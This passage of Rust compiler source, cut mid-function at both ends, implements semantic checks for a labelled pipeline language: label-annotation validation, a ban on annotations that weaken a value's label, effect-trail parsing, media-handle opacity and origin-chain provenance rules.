                put_interproc_summaries(None);
                let prev = cycle.get(key.as_str());
                // The join that keeps the iteration ascending.
                let merged = InterprocSummary {
                    return_internal: match prev {
                        Some(pv) => fresh.return_internal.join(&pv.return_internal),
                        None => fresh.return_internal,
                    },
                    param_reaches_return: fresh
                        .param_reaches_return
                        .iter()
                        .enumerate()
                        .map(|(i, r)| {
                            *r || prev
                                .and_then(|pv| pv.param_reaches_return.get(i).copied())
                                .unwrap_or(false)
                        })
                        .collect(),
                    param_sinks: fresh
                        .param_sinks
                        .iter()
                        .enumerate()
                        .map(|(i, sinks)| {
                            let mut acc = sinks.clone();
                            if let Some(old) = prev.and_then(|pv| pv.param_sinks.get(i)) {
                                for f in old {
                                    if !acc.contains(f) {
                                        acc.push(f.clone());
                                    }
                                }
                            }
                            acc.sort();
                            acc
                        })
                        .collect(),
                    cyclic: true,
                };
                next.insert(key.clone(), merged);
            }
            stabilized = next == cycle;
            cycle = next;
            if stabilized {
                break;
            }
        }
        if !stabilized {
            // The cap was reached: the component takes the conservative
            // TOP (§12.3) — sound by construction, and loud, never silent.
            for (key, unit) in &unordered {
                cycle.insert(key.clone(), conservative_summary(unit, None));
            }
        }
        summaries.extend(cycle);
    }

    put_interproc_summaries(Some(summaries));
}

// ── Label annotation validation (Наряд №322, ADR-0154) ───────────

/// Validate one label annotation, reporting a parse failure with the
/// annotation's span. Message follows the existing semantic convention
/// (context first, reason last) — e.g.
/// `label annotation '<private, bogus>' on parameter 's' of pattern 'p': unknown label word 'bogus'`.
fn validate_label_ann(ann: &LabelAnn, context: &str, errors: &mut Vec<SpannedError>) {
    if let Err(e) = parse_label_ann(&ann.raw) {
        errors.push(SpannedError::at(
            format!("label annotation '<{}>' on {}: {}", ann.raw, context, e),
            ann.span.clone(),
        ));
    }
}

/// №1027 (M1-6b): the let-annotation checks — the walk mirrors the
/// label inference (the SAME env discipline infer_stmt keeps: the
/// pattern parameters seed the env, the let bindings join their
/// annotations, the branches merge conservatively) and pins the two
/// loud rules:
///   (1) the annotation words validate (the №322 vocabulary — the
///       unknown word is the loud error, not a silent skip);
///   (2) an annotation may only STRENGTHEN the value's label: the
///       declared label must be REACHABLE from the actual one —
///       `join(actual, declared) == declared`. A weaker declaration
///       (`String<public, trusted>` on an exec return) would be a
///       silent downgrade — the ban the naryad states (annotations
///       must not become a quiet way to shed untrusted; the sanctioned
///       lowering stays the sanitizer path: redact/escape, №326/№274).
/// The unannotated lets walk untouched (the corpus compatibility).
fn check_let_annotation_labels(decl: &Declaration, errors: &mut Vec<SpannedError>) {
    #[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report-only
                                              // catch-all — the walk continues without a decision on these arm
                                              // shapes; every security decision lives in the LetBinding arm.
    fn check_stmts(
        stmts: &[Statement],
        env: &mut BTreeMap<String, Label>,
        errors: &mut Vec<SpannedError>,
        container: &str,
    ) {
        for st in stmts {
            match st {
                Statement::LetBinding {
                    name,
                    value,
                    label_ann,
                    ..
                } => {
                    let actual = expr_label(value, env);
                    let mut l = actual.clone();
                    if let Some(ann) = label_ann {
                        match parse_label_ann(&ann.raw) {
                            Ok(declared) => {
                                let joined = actual.join(&declared);
                                if joined != declared {
                                    errors.push(SpannedError::at(
                                        format!(
                                            "[LABEL_ANNOTATION] annotation '<{}>' on let '{}' in {} weakens the value's label: the actual label is '{}' but only '{}' is reachable — an annotation may only STRENGTHEN (the silent downgrade ban, №1027; the sanctioned lowering is the sanitizer path)",
                                            ann.raw,
                                            name,
                                            container,
                                            actual,
                                            declared
                                        ),
                                        ann.span.clone(),
                                    ));
                                }
                                l = joined;
                            }
                            Err(e) => {
                                validate_label_ann(
                                    ann,
                                    &format!("let '{}' in {}", name, container),
                                    errors,
                                );
                                let _ = e;
                            }
                        }
                    }
                    env.insert(name.clone(), l);
                }
                Statement::Assign { name, value, .. } => {
                    let l = expr_label(value, env);
                    env.insert(name.clone(), l);
                }
                Statement::Each {
                    variable,
                    iterable,
                    body,
                    ..
                } => {
                    let it = expr_label(iterable, env);
                    env.insert(variable.clone(), it);
                    check_stmts(body, env, errors, container);
                }
                Statement::While {
                    condition, body, ..
                } => {
                    let _ = expr_label(condition, env);
                    check_stmts(body, env, errors, container);
                }
                Statement::IfThen {
                    condition, body, ..
                } => {
                    let _ = expr_label(condition, env);
                    check_stmts(body, env, errors, container);
                }
                Statement::IfElseBlock {
                    condition,
                    then_body,
                    else_ifs,
                    else_body,
                    ..
                } => {
                    let _ = expr_label(condition, env);
                    check_stmts(then_body, env, errors, container);
                    for (_, body) in else_ifs {
                        check_stmts(body, env, errors, container);
                    }
                    if let Some(body) = else_body {
                        check_stmts(body, env, errors, container);
                    }
                }
                _ => {}
            }
        }
    }
    // The flows are declarative pipelines (no let statements in the
    // grammar) — the let annotations live in the pattern bodies only.
    let Declaration::Pattern(p) = decl else {
        return;
    };
    let container = format!("pattern '{}'", p.name);
    // The params seed the env — the SAME labels the inference uses
    // (the annotation on the parameter is the declared fact; parse it
    // too, so a labeled param feeds the actual side correctly).
    let mut env: BTreeMap<String, Label> = BTreeMap::new();
    for prm in &p.params {
        let mut l = Label::bottom();
        if let Some(ann) = &prm.label {
            if let Ok(parsed) = parse_label_ann(&ann.raw) {
                l = l.join(&parsed);
            }
        }
        env.insert(prm.name.clone(), l);
    }
    check_stmts(&p.body, &mut env, errors, &container);
}

/// Walk a declaration and validate every label annotation it carries.
///
/// Grammar-restricted positions (Наряд №322): pattern / learnable /
/// template / tool-method parameters, entity-type fields, and the type
/// position of entity record/simple declarations. Everywhere else a
/// `<...>` after a type name remains a parse error — annotations cannot
/// appear where the label system does not see them.
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn validate_decl_labels(decl: &Declaration, errors: &mut Vec<SpannedError>) {
    match decl {
        Declaration::Pattern(p) => {
            for prm in &p.params {
                if let Some(ann) = &prm.label {
                    validate_label_ann(
                        ann,
                        &format!("parameter '{}' of pattern '{}'", prm.name, p.name),
                        errors,
                    );
                }
            }
        }
        Declaration::LearnablePattern(lp) => {
            for prm in &lp.params {
                if let Some(ann) = &prm.label {
                    validate_label_ann(
                        ann,
                        &format!(
                            "parameter '{}' of learnable pattern '{}'",
                            prm.name, lp.name
                        ),
                        errors,
                    );
                }
            }
        }
        Declaration::Template(t) => {
            for prm in &t.params {
                if let Some(ann) = &prm.label {
                    validate_label_ann(
                        ann,
                        &format!("parameter '{}' of template '{}'", prm.name, t.name),
                        errors,
                    );
                }
            }
        }
        Declaration::Tool(t) => {
            for m in &t.methods {
                for prm in &m.params {
                    if let Some(ann) = &prm.label {
                        validate_label_ann(
                            ann,
                            &format!(
                                "parameter '{}' of tool method '{}.{}'",
                                prm.name, t.name, m.name
                            ),
                            errors,
                        );
                    }
                }
            }
        }
        Declaration::EntityType(e) => {
            for f in &e.fields {
                if let Some(ann) = &f.label {
                    validate_label_ann(
                        ann,
                        &format!("field '{}' of entity type '{}'", f.name, e.name),
                        errors,
                    );
                }
            }
        }
        Declaration::EntityRecord(e) => {
            if let Some(ann) = &e.label {
                validate_label_ann(ann, &format!("entity '{}'", e.name), errors);
            }
        }
        Declaration::EntitySimple(e) => {
            if let Some(ann) = &e.label {
                validate_label_ann(ann, &format!("entity '{}'", e.name), errors);
            }
        }
        Declaration::Flow(f) => {
            // №967 (gh#1954, ADR-0154 §13.8 п.2): the output terminator
            // annotation is a grammar position the label system now sees —
            // the parse validation rides the same №322 pass. The §12.2
            // CLAIM check (the declared set must cover the computed edge)
            // lives in the sink-clearance walk where the edge is computed;
            // here the annotation must merely be a well-formed label.
            if let Some(ann) = &f.output_ann {
                validate_label_ann(
                    ann,
                    &format!("the output terminator of flow '{}'", f.name),
                    errors,
                );
            }
        }
        _ => {}
    }
}

// ── Effect trail (Наряд №324, ADR-0154 §9) ───────────────────────────

/// Parse the declared effect-trail words (`"io, audit"`) into a set.
/// Errors (unknown word / duplicate) are loud; `⟨⟩` (empty raw) is the
/// zero-effect declaration.
fn parse_effect_set(ann: &EffectAnn) -> Result<EffectSet, String> {
    let raw = ann.raw.trim();
    if raw.is_empty() {
        return Ok(EffectSet::new());
    }
    let mut set = EffectSet::new();
    for word in raw.split(',') {
        let w = word.trim();
        match Effect::parse_word(w) {
            Some(e) => {
                if !set.insert(e) {
                    return Err(format!("duplicate effect word '{w}'"));
                }
            }
            None => return Err(format!("unknown effect word '{w}'")),
        }
    }
    Ok(set)
}

/// Validate one effect trail, reporting a bad word with the trail's
/// span (same convention as `validate_label_ann`).
fn validate_effect_ann(ann: &EffectAnn, context: &str, errors: &mut Vec<SpannedError>) {
    if let Err(e) = parse_effect_set(ann) {
        errors.push(SpannedError::at(
            format!("effect trail '⟨{}⟩' on {}: {}", ann.raw, context, e),
            ann.span.clone(),
        ));
    }
}

// ── Media handle opacity (Наряд №331, ADR-0114 / ADR-0162 §2.5) ──────
//
// Media handles (`Value::Media`: Image/Audio/VideoFrame/VideoSegment)
// are opaque: bytes NEVER live in `Value`, so any field access on a
// media-typed expression is a COMPILE error (loud, with span) — bytes
// are reachable only through the sanctioned materialization sink
// (`media_save`, №325-gated). The language has no other byte-extraction
// syntax on handles; this pass closes the syntactic surface there is.

/// Builtins that PRODUCE a media handle (the four per-type stores +
/// `media_retain`, which returns the same handle).
fn is_media_producing_builtin(name: &str) -> bool {
    matches!(
        name,
        "media_store_image"
            | "media_store_audio"
            | "media_store_video_frame"
            | "media_store_video_segment"
            | "media_retain"
    )
}

/// `true` when the expression's value is a media handle by direct
/// construction (a producing builtin call).
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn is_media_binding_expr(value: &Expr) -> bool {
    match value {
        Expr::FnCall { name, .. } => is_media_producing_builtin(name),
        // №332 (ADR-0164 §7.4): the perception constructions produce
        // media handles too — a bound Lift (`from <origin>
        // media_store_*(...)`) and a source capture (`source <origin>`)
        // are opaque handles like any other.
        Expr::ProvBind { inner, .. } => {
            matches!(inner.as_ref(), Expr::FnCall { name, .. } if is_media_producing_builtin(name))
        }
        Expr::HandleSource { .. } => true,
        _ => false,
    }
}

/// Is this expression's static bottom a media-typed binding?
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn media_typed_object(object: &Expr, media_vars: &std::collections::HashSet<String>) -> bool {
    match object {
        Expr::Ident { name, .. } => media_vars.contains(name),
        Expr::FnCall { name, .. } => is_media_producing_builtin(name),
        // №332: perception constructions are media-typed bottoms too.
        Expr::HandleSource { .. } => true,
        Expr::ProvBind { inner, .. } => {
            matches!(inner.as_ref(), Expr::FnCall { name, .. } if is_media_producing_builtin(name))
        }
        _ => false,
    }
}

/// Walk one expression for field accesses on media-typed objects and
/// for further media bindings (recursively).
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn check_media_expr(
    expr: &Expr,
    media_vars: &mut std::collections::HashSet<String>,
    container: &str,
    violations: &mut Vec<MediaOpacityViolation>,
) {
    match expr {
        Expr::FieldAccess {
            object,
            field,
            span,
        } => {
            if media_typed_object(object, media_vars) {
                violations.push(MediaOpacityViolation {
                    container: container.to_string(),
                    field: field.clone(),
                    span: span.clone(),
                });
            } else {
                check_media_expr(object, media_vars, container, violations);
            }
        }
        Expr::FnCall { name, args, .. } => {
            // The call NAME may be a media binding (checked by the caller
            // when binding); the arguments still need the field-access walk.
            let _ = name;
            for a in args {
                check_media_expr(a, media_vars, container, violations);
            }
        }
        Expr::QualifiedCall { args, .. } => {
            for a in args {
                check_media_expr(a, media_vars, container, violations);
            }
        }
        Expr::BinaryOp { left, right, .. } => {
            check_media_expr(left, media_vars, container, violations);
            check_media_expr(right, media_vars, container, violations);
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            check_media_expr(condition, media_vars, container, violations);
            check_media_expr(then_branch, media_vars, container, violations);
            check_media_expr(else_branch, media_vars, container, violations);
        }
        Expr::List { items, .. } => {
            for i in items {
                check_media_expr(i, media_vars, container, violations);
            }
        }
        Expr::IndexAccess { object, index, .. } => {
            check_media_expr(object, media_vars, container, violations);
            check_media_expr(index, media_vars, container, violations);
        }
        Expr::StructLit { fields, .. } => {
            for v in fields.values() {
                check_media_expr(v, media_vars, container, violations);
            }
        }
        Expr::BlockIfElse {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            check_media_expr(condition, media_vars, container, violations);
            check_media_stmts(then_body, media_vars, container, violations);
            for (cond, body) in else_ifs {
                check_media_expr(cond, media_vars, container, violations);
                check_media_stmts(body, media_vars, container, violations);
            }
            if let Some(eb) = else_body {
                check_media_stmts(eb, media_vars, container, violations);
            }
        }
        Expr::MatchExpr {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            check_media_expr(scrutinee, media_vars, container, violations);
            for arm in arms {
                check_media_stmts(arm.body(), media_vars, container, violations);
            }
            if let Some(eb) = else_body {
                check_media_stmts(eb, media_vars, container, violations);
            }
        }
        Expr::Try { expr, .. } => {
            check_media_expr(expr, media_vars, container, violations);
        }
        _ => {}
    }
}

/// Walk statements, tracking media-typed bindings (direct production
/// calls and one-step aliases) and checking every expression.
fn check_media_stmts(
    stmts: &[Statement],
    media_vars: &mut std::collections::HashSet<String>,
    container: &str,
    violations: &mut Vec<MediaOpacityViolation>,
) {
    for s in stmts {
        match s {
            Statement::LetBinding { name, value, .. } => {
                check_media_expr(value, media_vars, container, violations);
                if is_media_binding_expr(value) {
                    media_vars.insert(name.clone());
                } else if let Expr::Ident { name: src, .. } = value {
                    if media_vars.contains(src) {
                        media_vars.insert(name.clone());
                    }
                }
            }
            Statement::Assign { name, value, .. } => {
                check_media_expr(value, media_vars, container, violations);
                if is_media_binding_expr(value) {
                    media_vars.insert(name.clone());
                }
            }
            Statement::Each {
                variable,
                iterable,
                body,
                ..
            } => {
                let _ = variable;
                check_media_expr(iterable, media_vars, container, violations);
                check_media_stmts(body, media_vars, container, violations);
            }
            Statement::EachWithIndex {
                item_var,
                iterable,
                body,
                ..
            } => {
                let _ = item_var;
                check_media_expr(iterable, media_vars, container, violations);
                check_media_stmts(body, media_vars, container, violations);
            }
            Statement::While {
                condition, body, ..
            } => {
                check_media_expr(condition, media_vars, container, violations);
                check_media_stmts(body, media_vars, container, violations);
            }
            Statement::IfElseBlock {
                condition,
                then_body,
                else_ifs,
                else_body,
                ..
            } => {
                check_media_expr(condition, media_vars, container, violations);
                check_media_stmts(then_body, media_vars, container, violations);
                for (cond, body) in else_ifs {
                    check_media_expr(cond, media_vars, container, violations);
                    check_media_stmts(body, media_vars, container, violations);
                }
                if let Some(eb) = else_body {
                    check_media_stmts(eb, media_vars, container, violations);
                }
            }
            Statement::IfThen {
                condition, body, ..
            } => {
                check_media_expr(condition, media_vars, container, violations);
                check_media_stmts(body, media_vars, container, violations);
            }
            Statement::Return { value, .. } => {
                check_media_expr(value, media_vars, container, violations);
            }
            Statement::ExprStmt { expr, .. } => {
                check_media_expr(expr, media_vars, container, violations);
            }
            Statement::Match {
                scrutinee,
                arms,
                else_body,
                ..
            } => {
                check_media_expr(scrutinee, media_vars, container, violations);
                for arm in arms {
                    check_media_stmts(arm.body(), media_vars, container, violations);
                }
                if let Some(eb) = else_body {
                    check_media_stmts(eb, media_vars, container, violations);
                }
            }
            Statement::Memorize(m) => {
                check_media_expr(&m.value, media_vars, container, violations);
            }
            Statement::Forget(f) => {
                check_media_expr(&f.query, media_vars, container, violations);
            }
            Statement::Relate(r) => {
                check_media_expr(&r.from, media_vars, container, violations);
                check_media_expr(&r.to, media_vars, container, violations);
            }
            Statement::Break | Statement::Continue => {}
        }
    }
}

/// One opacity violation (№331): a field access whose object bottoms out
/// at a media-typed binding/call. Collected by `media_opacity_violations`;
/// consumed by `check_program` (semantic errors) and the audit Category-A
/// check `MEDIA_HANDLE_OPAQUE` (the compile_program path).
pub struct MediaOpacityViolation {
    pub container: String,
    pub field: String,
    pub span: Span,
}

impl MediaOpacityViolation {
    /// The stable compile-error text (pinned by examples/w1_handle_opaque).
    pub fn message(&self) -> String {
        format!(
            "media handle is opaque (ADR-0114): field access '.{}' on a media \
             handle in {} — bytes never live in Value; use the sanctioned \
             materialization sink (media_save), gated by №325",
            self.field, self.container
        )
    }
}

/// Public entry point: every field access on a media-typed expression in
/// every statement container (the same containers the №324 effect fixpoint
/// walks). See ADR-0162 §2.5.
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
pub fn media_opacity_violations(declarations: &[Declaration]) -> Vec<MediaOpacityViolation> {
    let mut violations = Vec::new();
    for decl in declarations {
        match decl {
            Declaration::Pattern(p) => {
                let mut media_vars = std::collections::HashSet::new();
                // Params are typed (name: Type) — no media params exist
                // until №332 lands the perception AST; none to pre-track.
                check_media_stmts(
                    &p.body,
                    &mut media_vars,
                    &format!("pattern '{}'", p.name),
                    &mut violations,
                );
            }
            Declaration::LearnablePattern(_) => {
                // A learnable pattern is prompt-declared (no statement body
                // — the №324 effect walker treats it as an LLM call by
                // construction). Nothing to walk here.
            }
            Declaration::Tool(t) => {
                for m in &t.methods {
                    let mut media_vars = std::collections::HashSet::new();
                    check_media_stmts(
                        &m.body,
                        &mut media_vars,
                        &format!("tool method '{}.{}'", t.name, m.name),
                        &mut violations,
                    );
                }
            }
            _ => {}
        }
    }
    violations
}

// ── Origin chain (Наряд №332, ADR-0164 §7.4) ─────────────────────────
//
// The rule: a media handle without origin is NOT constructed. Every
// handle-producing construction must be traceable to a declared source:
//   - `source <origin>`  (HandleSource) — the origin IS the source;
//   - `from <origin> media_store_*(...)` (ProvBind over the Lift) — the
//     bind attaches the construction to the declared origin;
//   - `vision_generate` handles carry the №241 manifest (generation
//     provenance already exists — out of this rule's scope).
// Illegal positions (a construction nested inside another expression, a
// direct `media_source_capture`/`media_bind_origin` builtin call, an
// unknown origin name) are loud violations. The check runs in BOTH
// compile paths: check_program (semantic errors) and audit_category_a
// (ORIGIN_REQUIRED, Category-A) — mirroring the №331 opacity split.

/// What the origin pass tracks per construction site.
pub struct OriginViolation {
    pub message: String,
    pub span: Span,
}

/// The declared origin kinds (generation handles are Lift+ProvBind /
/// vision_generate manifests — `source` capture is camera|file only,
/// enforced in the runtime dispatch).
const ORIGIN_KINDS: &[&str] = &["camera", "file", "generation", "likeness"];
const ORIGIN_FIELDS: &[&str] = &["kind", "media", "label", "path"];

fn validate_origin_decls(declarations: &[Declaration], errors: &mut Vec<SpannedError>) {
    for decl in declarations {
        if let Declaration::Origin(o) = decl {
            let compiled = match crate::bytecode::CompiledOriginDecl::from_ast(o) {
                Ok(c) => c,
                Err(e) => {
                    errors.push(SpannedError::at(e, o.span.clone()));
                    continue;
                }
            };
            // kind vocabulary
            if !ORIGIN_KINDS.contains(&compiled.kind.as_str()) {
                errors.push(SpannedError::at(
                    format!(
                        "origin '{}': unknown kind '{}' (expected {})",
                        o.name,
                        compiled.kind,
                        ORIGIN_KINDS.join(" | ")
                    ),
                    o.span.clone(),
                ));
            }
            // media vocabulary
            if crate::media::MediaKind::from_slug(&compiled.media).is_err() {
                // from_slug's message names the expected words; re-anchor it.
                errors.push(SpannedError::at(
                    format!(
                        "origin '{}': {}",
                        o.name,
                        crate::media::MediaKind::from_slug(&compiled.media)
                            .err()
                            .unwrap_or_default()
                    ),
                    o.span.clone(),
                ));
            }
            // label vocabulary — poisoned is NOT constructible via a
            // declaration (quarantine comes only from the taint machinery).
            if crate::media::parse_sensitivity(&compiled.conf).is_err() {
                errors.push(SpannedError::at(
                    format!(
                        "origin '{}': {}",
                        o.name,
                        crate::media::parse_sensitivity(&compiled.conf)
                            .err()
                            .unwrap_or_default()
                    ),
                    o.span.clone(),
                ));
            }
            // unknown fields are loud (a typo must never silently no-op)
            for (k, _) in &o.fields {
                if !ORIGIN_FIELDS.contains(&k.as_str()) {
                    errors.push(SpannedError::at(
                        format!(
                            "origin '{}': unknown field '{}' (expected {})",
                            o.name,
                            k,
                            ORIGIN_FIELDS.join(" | ")
                        ),
                        o.span.clone(),
                    ));
                }
            }
        }
    }
}

/// Public entry point: the origin-chain rule over every statement
/// container (the same containers the №331 opacity pass walks).
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
pub fn media_origin_violations(declarations: &[Declaration]) -> Vec<OriginViolation> {
    // №337 (ADR-0166 §2.3): name → declared kind — the generation
    // contract message needs the KIND of the bound origin. Declared
    // origins that fail compilation (validate_origin_decls) simply do
    // not join the map — their own loud error already fired.
    let origins: std::collections::HashMap<String, String> = declarations
        .iter()
        .filter_map(|d| match d {
            Declaration::Origin(o) => crate::bytecode::CompiledOriginDecl::from_ast(o)
                .ok()
                .map(|c| (c.name, c.kind)),
            _ => None,
        })
        .collect();
    let mut violations = Vec::new();
    for decl in declarations {
        match decl {
            Declaration::Pattern(p) => {
                let mut media_vars = std::collections::HashSet::new();
                check_origin_stmts(
                    &p.body,
                    &mut media_vars,
                    &origins,
                    &format!("pattern '{}'", p.name),
                    &mut violations,
                );
            }
            Declaration::Tool(t) => {
                for m in &t.methods {
                    let mut media_vars = std::collections::HashSet::new();
                    check_origin_stmts(
                        &m.body,
                        &mut media_vars,
                        &origins,
                        &format!("tool method '{}.{}'", t.name, m.name),
                        &mut violations,
                    );
                }
            }
            _ => {}
        }
    }
    violations
}

fn push_origin(violations: &mut Vec<OriginViolation>, span: &Span, message: String) {
    violations.push(OriginViolation {
        message,
        span: span.clone(),
    });
}

/// The construction forms the origin rule accepts at a binding site.
enum BindingForm {
    /// `source <origin>` — the origin is the source.
    Source(String),
    /// `from <origin> media_store_*(...)` — a bound Lift.
    BoundLift(String),
    /// An existing handle variable (alias) — inherits its binding state.
    Alias(String),
    /// Anything else: not a handle construction (checked for nested
    /// violations by the walker).
    Other,
}

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn classify_binding(value: &Expr) -> BindingForm {
    match value {
        Expr::HandleSource { origin, .. } => BindingForm::Source(origin.clone()),
        Expr::ProvBind { origin, inner, .. } => {
            if matches!(inner.as_ref(), Expr::FnCall { name, .. } if is_media_producing_builtin(name))
            {
                BindingForm::BoundLift(origin.clone())
            } else {
                BindingForm::Other
            }
        }
        Expr::Ident { name, .. } => BindingForm::Alias(name.clone()),
        _ => BindingForm::Other,
    }
}

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn check_origin_stmts(
    stmts: &[Statement],
    media_vars: &mut std::collections::HashSet<String>,
    origins: &std::collections::HashMap<String, String>,
    container: &str,
    violations: &mut Vec<OriginViolation>,
) {
    for s in stmts {
        match s {
            Statement::LetBinding {
                name, value, span, ..
            }
            | Statement::Assign { name, value, span } => {
                match classify_binding(value) {
                    BindingForm::Source(origin) => {
                        if !origins.contains_key(&origin) {
                            push_origin(
                                violations,
                                span,
                                format!(
                                    "origin chain violation (ORIGIN_REQUIRED): source '{}' in {} names no declared origin — declare 'origin {} {{ kind: ..., media: ..., label: ... }}' (ADR-0164)",
                                    origin, container, origin
                                ),
                            );
                        }
                        media_vars.insert(name.clone());
                    }
                    BindingForm::BoundLift(origin) => {
                        if !origins.contains_key(&origin) {
                            push_origin(
                                violations,
                                span,
                                format!(
                                    "origin chain violation (ORIGIN_REQUIRED): from '{}' in {} names no declared origin (ADR-0164)",
                                    origin, container
                                ),
                            );
                        }
                        media_vars.insert(name.clone());
                    }
                    BindingForm::Alias(src) => {
                        if media_vars.contains(&src) {
                            media_vars.insert(name.clone());
                        }
                    }
                    BindingForm::Other => {
                        // Nested constructions (a bare Lift, a stray
                        // source/from, a direct builtin call) are loud.
                        check_origin_expr(value, origins, container, violations);
                    }
                }
            }
            Statement::ExprStmt { expr, .. } => {
                // A construction as a bare statement is a discarded handle —
                // the origin rule still refuses unbound Lifts (bytes enter
                // the store without provenance, even if the value is dropped).
                if let Expr::ProvBind { .. } = expr {
                    // `from o media_store_image(...)` as a statement: legal
                    // shape (bind + discard) — inner construction is bound.
                } else {
                    check_origin_expr(expr, origins, container, violations);
                }
            }
            Statement::Return { value, .. } => {
                if !matches!(value, Expr::HandleSource { .. } | Expr::ProvBind { .. }) {
                    check_origin_expr(value, origins, container, violations);
                }
            }
            Statement::Each { iterable, body, .. } => {
                check_origin_expr(iterable, origins, container, violations);
                check_origin_stmts(body, media_vars, origins, container, violations);
            }
            Statement::EachWithIndex { iterable, body, .. } => {
                check_origin_expr(iterable, origins, container, violations);
                check_origin_stmts(body, media_vars, origins, container, violations);
            }
            Statement::While { body, .. } => {
                check_origin_stmts(body, media_vars, origins, container, violations);
            }
            Statement::IfElseBlock {
                then_body,
                else_ifs,
                else_body,
                ..
            } => {
                check_origin_stmts(then_body, media_vars, origins, container, violations);
                for (_, b) in else_ifs {
                    check_origin_stmts(b, media_vars, origins, container, violations);
                }
                if let Some(eb) = else_body {
                    check_origin_stmts(eb, media_vars, origins, container, violations);
                }
            }
            Statement::IfThen { body, .. } => {
                check_origin_stmts(body, media_vars, origins, container, violations);
            }
            Statement::Match {
                arms, else_body, ..
            } => {
                for arm in arms {
                    check_origin_stmts(arm.body(), media_vars, origins, container, violations);
                }
                if let Some(eb) = else_body {
                    check_origin_stmts(eb, media_vars, origins, container, violations);
                }
            }
            _ => {}
        }
    }
}

/// Nested-expression check: handle constructions are illegal outside
/// binding initializers.
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn check_origin_expr(
    expr: &Expr,
    origins: &std::collections::HashMap<String, String>,
    container: &str,
    violations: &mut Vec<OriginViolation>,
) {
    match expr {
        Expr::HandleSource { origin, span } => {
            push_origin(
                violations,
                span,
                format!(
                    "origin chain violation (ORIGIN_REQUIRED): 'source {}' in {} is only legal as a binding initializer (`let h = source {}`) — a source handle must be bound to a variable to be tracked (ADR-0164)",
                    origin, container, origin
                ),
            );
        }
        Expr::ProvBind {
            origin,
            inner,
            span,
        } => {
            if !matches!(inner.as_ref(), Expr::FnCall { name, .. } if is_media_producing_builtin(name))
            {
                // №337 (ADR-0166 §2.3): a GENERATION bind over a
                // non-construction is the "generation lift without
                // synthetic: true" hole — the refusal names the marking
                // contract (an alias bind would either skip the marking
                // or falsify it — captured bytes marked synthetic).
                let msg = if origins.get(origin).map(|k| k.as_str()) == Some("generation") {
                    format!(
                        "origin chain violation (ORIGIN_REQUIRED): 'from {}' in {} must wrap a fresh handle construction (media_store_*) — a GENERATION lift sets synthetic: true on the new store entry (ADR-0166 §2.3); binding an existing handle would skip or falsify the Art. 50 marking",
                        origin, container
                    )
                } else {
                    format!(
                        "origin chain violation (ORIGIN_REQUIRED): 'from {}' in {} must wrap a handle construction (media_store_*) — a bind attaches provenance to a NEW handle (ADR-0164)",
                        origin, container
                    )
                };
                push_origin(violations, span, msg);
            }
            check_origin_expr(inner, origins, container, violations);
        }
        Expr::FnCall { name, args, span } => {
            if matches!(
                name.as_str(),
                "media_store_image"
                    | "media_store_audio"
                    | "media_store_video_frame"
                    | "media_store_video_segment"
            ) {
                push_origin(
                    violations,
                    span,
                    format!(
                        "origin chain violation (ORIGIN_REQUIRED): bare {} in {} — a handle without origin is not constructed (§7.4); wrap it: 'from <origin> {}(...)' with a declared origin (ADR-0164)",
                        name, container, name
                    ),
                );
            }
            if matches!(name.as_str(), "media_source_capture" | "media_bind_origin") {
                push_origin(
                    violations,
                    span,
                    format!(
                        "origin chain violation (ORIGIN_REQUIRED): direct {} call in {} — use the source/from syntax (ADR-0164)",
                        name, container
                    ),
                );
            }
            for a in args {
                check_origin_expr(a, origins, container, violations);
            }
        }
        Expr::QualifiedCall { args, .. } => {
            for a in args {
                check_origin_expr(a, origins, container, violations);
            }
        }
        Expr::BinaryOp { left, right, .. } => {
            check_origin_expr(left, origins, container, violations);
            check_origin_expr(right, origins, container, violations);
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            check_origin_expr(condition, origins, container, violations);
            check_origin_expr(then_branch, origins, container, violations);
            check_origin_expr(else_branch, origins, container, violations);
        }
        Expr::List { items, .. } => {
            for i in items {
                check_origin_expr(i, origins, container, violations);
            }
        }
        Expr::IndexAccess { object, index, .. } => {
            check_origin_expr(object, origins, container, violations);
            check_origin_expr(index, origins, container, violations);
        }
        Expr::StructLit { fields, .. } => {
            for v in fields.values() {
                check_origin_expr(v, origins, container, violations);
            }
        }
        Expr::BlockIfElse {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            check_origin_expr(condition, origins, container, violations);
            check_origin_stmts(
                then_body,
                &mut std::collections::HashSet::new(),
                origins,
                container,
                violations,
            );
            for (_, b) in else_ifs {
                check_origin_stmts(
                    b,
                    &mut std::collections::HashSet::new(),
                    origins,
                    container,
                    violations,
                );
            }
            if let Some(eb) = else_body {
                check_origin_stmts(
                    eb,
                    &mut std::collections::HashSet::new(),
                    origins,
                    container,
                    violations,
                );
            }
        }
        Expr::MatchExpr {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            check_origin_expr(scrutinee, origins, container, violations);
            for arm in arms {
                for st in arm.body() {
                    check_origin_expr_stmt(st, origins, container, violations);
                }
            }
            if let Some(eb) = else_body {
                for st in eb {
                    check_origin_expr_stmt(st, origins, container, violations);
                }
            }
        }
        Expr::Try { expr, .. } => {
